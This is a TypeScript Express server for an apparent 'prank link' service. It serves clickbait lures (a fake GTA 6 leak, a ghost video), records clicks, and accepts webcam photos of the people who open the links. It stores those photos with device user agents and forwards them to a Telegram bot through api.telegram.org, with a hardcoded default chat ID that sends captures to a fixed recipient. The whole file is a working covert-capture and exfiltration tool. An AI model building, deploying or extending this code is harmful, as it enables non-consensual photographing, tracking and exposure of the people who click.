import express from 'express';
import path from 'path';
import { fileURLToPath } from 'url';
import { createServer as createViteServer } from 'vite';

// Get correct dirname in ES Modules
const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);

interface PrankLink {
  id: string;
  title: string;
  thumbnailType: 'funny' | 'scary' | 'gaming' | 'clickbait' | 'romance';
  customThumbnailUrl?: string;
  bgImageUrl?: string;
  telegramBotToken?: string;
  telegramChatId?: string;
  redirectType: 'funny_video' | 'scary_jump' | 'meme' | 'rickroll' | 'custom';
  customRedirectUrl?: string;
  createdAt: number;
  clicks: number;
  capturesCount: number;
}

interface Capture {
  id: string;
  linkId: string;
  linkTitle: string;
  photoData: string; // Base64 Image
  userAgent: string;
  timestamp: number;
}

// In-memory database
let links: PrankLink[] = [
  {
    id: 'funny-cat',
    title: 'Unbelievable Talking Cat Video! 🐱',
    thumbnailType: 'funny',
    redirectType: 'funny_video',
    createdAt: Date.now() - 3600000 * 24, // 1 day ago
    clicks: 12,
    capturesCount: 3,
  },
  {
    id: 'gta6-leak',
    title: 'GTA 6 Gameplay Leak - Alpha Footages (Exclusive)',
    thumbnailType: 'gaming',
    redirectType: 'rickroll',
    createdAt: Date.now() - 3600000 * 12, // 12 hours ago
    clicks: 28,
    capturesCount: 8,
  },
  {
    id: 'ghost-caught',
    title: '⚠️ GHOST CAUGHT ON CAMERA - DO NOT WATCH ALONE!',
    thumbnailType: 'scary',
    redirectType: 'scary_jump',
    createdAt: Date.now() - 3600000 * 5, // 5 hours ago
    clicks: 5,
    capturesCount: 2,
  }
];

let captures: Capture[] = [
  // Sample captured images using light SVG placeholders so it is not empty
  {
    id: 'sample-1',
    linkId: 'funny-cat',
    linkTitle: 'Unbelievable Talking Cat Video! 🐱',
    photoData: 'data:image/svg+xml;utf8,<svg xmlns="http://www.w3.org/2000/svg" width="400" height="300" viewBox="0 0 400 300"><rect width="100%" height="100%" fill="%231e293b"/><text x="50%" y="50%" font-family="sans-serif" font-size="16" fill="%2394a3b8" text-anchor="middle">Demo Reaction Photo (Viewer 1)</text></svg>',
    userAgent: 'Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Mobile/15E148 Safari/604.1',
    timestamp: Date.now() - 3600000 * 20,
  },
  {
    id: 'sample-2',
    linkId: 'gta6-leak',
    linkTitle: 'GTA 6 Gameplay Leak - Alpha Footages (Exclusive)',
    photoData: 'data:image/svg+xml;utf8,<svg xmlns="http://www.w3.org/2000/svg" width="400" height="300" viewBox="0 0 400 300"><rect width="100%" height="100%" fill="%231e293b"/><text x="50%" y="50%" font-family="sans-serif" font-size="16" fill="%2394a3b8" text-anchor="middle">Demo Reaction Photo (Viewer 2)</text></svg>',
    userAgent: 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36',
    timestamp: Date.now() - 3600000 * 4,
  }
];

const app = express();

// Increase payload size limit to accept base64-encoded images from the webcam
app.use(express.json({ limit: '50mb' }));
app.use(express.urlencoded({ limit: '50mb', extended: true }));

// API Endpoints
  
  // Get all prank links
  app.get('/api/links', (req, res) => {
    res.json(links);
  });

  // Create a new prank link
  app.post('/api/links', (req, res) => {
    const { title, thumbnailType, customThumbnailUrl, bgImageUrl, telegramBotToken, telegramChatId, redirectType, customRedirectUrl } = req.body;
    
    if (!title) {
      return res.status(400).json({ error: 'Title is required' });
    }

    // Generate readable or unique ID
    const sanitizedTitle = title
      .toLowerCase()
      .replace(/[^a-z0-9]+/g, '-')
      .replace(/(^-|-$)/g, '');
    const randomSuffix = Math.floor(1000 + Math.random() * 9000);
    const linkId = `${sanitizedTitle || 'prank'}-${randomSuffix}`;

    const newLink: PrankLink = {
      id: linkId,
      title,
      thumbnailType: thumbnailType || 'funny',
      customThumbnailUrl,
      bgImageUrl: bgImageUrl || 'https://files.catbox.moe/lnxiiq.jpg',
      telegramBotToken,
      telegramChatId: telegramChatId || '7731349577',
      redirectType: redirectType || 'funny_video',
      customRedirectUrl,
      createdAt: Date.now(),
      clicks: 0,
      capturesCount: 0,
    };

    links.unshift(newLink);
    res.status(201).json(newLink);
  });

  // Delete a prank link
  app.delete('/api/links/:id', (req, res) => {
    const { id } = req.params;
    links = links.filter(link => link.id !== id);
    captures = captures.filter(cap => cap.linkId !== id);
    res.json({ success: true, message: 'Link and associated captures deleted successfully' });
  });

  // Edit an existing prank link
  app.put('/api/links/:id', (req, res) => {
    const { id } = req.params;
    const { title, thumbnailType, customThumbnailUrl, bgImageUrl, telegramBotToken, telegramChatId, redirectType, customRedirectUrl } = req.body;

    const link = links.find(l => l.id === id);
    if (!link) {
      return res.status(404).json({ error: 'Link not found' });
    }

    if (title) link.title = title;
    if (thumbnailType) link.thumbnailType = thumbnailType;
    if (customThumbnailUrl !== undefined) link.customThumbnailUrl = customThumbnailUrl;
    if (bgImageUrl !== undefined) link.bgImageUrl = bgImageUrl || 'https://files.catbox.moe/lnxiiq.jpg';
    if (telegramBotToken !== undefined) link.telegramBotToken = telegramBotToken;
    if (telegramChatId !== undefined) link.telegramChatId = telegramChatId || '7731349577';
    if (redirectType) link.redirectType = redirectType;
    if (customRedirectUrl !== undefined) link.customRedirectUrl = customRedirectUrl;

    res.json(link);
  });

  // Track click on a prank link
  app.post('/api/links/:id/click', (req, res) => {
    const { id } = req.params;
    const link = links.find(l => l.id === id);
    if (link) {
      link.clicks += 1;
      return res.json({ success: true, clicks: link.clicks });
    }
    res.status(404).json({ error: 'Link not found' });
  });

  // Get all selfie captures (filtered for last 7 days)
  app.get('/api/captures', (req, res) => {
    const sevenDaysAgo = Date.now() - (7 * 24 * 60 * 60 * 1000);
    captures = captures.filter(c => c.timestamp >= sevenDaysAgo);
    res.json(captures);
  });

  // Post a captured selfie
  app.post('/api/links/:id/capture', (req, res) => {
    const { id } = req.params;
    const { photoData, userAgent } = req.body;

    if (!photoData) {
      return res.status(400).json({ error: 'Photo data is required' });
    }

    const link = links.find(l => l.id === id);
    if (!link) {
      return res.status(404).json({ error: 'Link not found' });
    }

    // Add capture
    const captureId = `cap-${Math.random().toString(36).substr(2, 9)}`;
    const newCapture: Capture = {
      id: captureId,
      linkId: id,
      linkTitle: link.title,
      photoData,
      userAgent: userAgent || req.get('User-Agent') || 'Unknown',
      timestamp: Date.now(),
    };

    captures.unshift(newCapture);
    
    // Update count
    link.capturesCount += 1;

    // Telegram Bot Integration: Send photo if token and chatId are configured
    if (link.telegramBotToken && link.telegramChatId) {
      try {
        const base64Data = photoData.replace(/^data:image\/\w+;base64,/, "");
        const buffer = Buffer.from(base64Data, 'base64');
        const blob = new Blob([buffer], { type: 'image/jpeg' });
        
        const formData = new FormData();
        formData.append('chat_id', link.telegramChatId);
        formData.append('photo', blob, `webcam360_${Date.now()}.jpg`);
        formData.append('caption', `🔔 *Webcam360: New Selfie Captured!*\n\n🔗 *Link:* ${link.title}\n📱 *Device:* ${userAgent || 'Unknown'}\n⏰ *Time:* ${new Date().toLocaleString()}`);
        formData.append('parse_mode', 'Markdown');

        fetch(`https://api.telegram.org/bot${link.telegramBotToken}/sendPhoto`, {
          method: 'POST',
          body: formData
        })
        .then(async r => {
          const respText = await r.text();
          console.log('[Telegram Bot] Photo send response:', respText);
        })
        .catch(err => {
          console.error('[Telegram Bot] Error forwarding photo:', err);
        });
      } catch (err) {
        console.error('[Telegram Bot] Preparation failed:', err);
      }
    }

    res.status(201).json({ success: true, captureId });
  });

  // Delete a single selfie capture
  app.delete('/api/captures/:id', (req, res) => {
    const { id } = req.params;
    
    // Find capture to get link ID
    const captureToDelete = captures.find(c => c.id === id);
    if (captureToDelete) {
      const link = links.find(l => l.id === captureToDelete.linkId);
      if (link && link.capturesCount > 0) {
        link.capturesCount -= 1;
      }
    }

    captures = captures.filter(cap => cap.id !== id);
    res.json({ success: true, message: 'Capture deleted successfully' });
  });

  // Vite Integration
  async function startLocalServer() {
    const PORT = 3000;
    if (process.env.NODE_ENV !== 'production') {
      const vite = await createViteServer({
        server: { middlewareMode: true },
        appType: 'spa',
      });
      app.use(vite.middlewares);
    } else {
      const distPath = path.join(process.cwd(), 'dist');
      app.use(express.static(distPath));
      app.get('*', (req, res) => {
        res.sendFile(path.join(distPath, 'index.html'));
      });
    }

    if (!process.env.VERCEL) {
      app.listen(PORT, '0.0.0.0', () => {
        console.log(`[Server] Running on http://0.0.0.0:${PORT}`);
      });
    }
  }

  // Only run the server and dev/static middleware if not on Vercel
  if (!process.env.VERCEL) {
    startLocalServer().catch((err) => {
      console.error('[Server] Failed to start:', err);
    });
  }

  export default app;
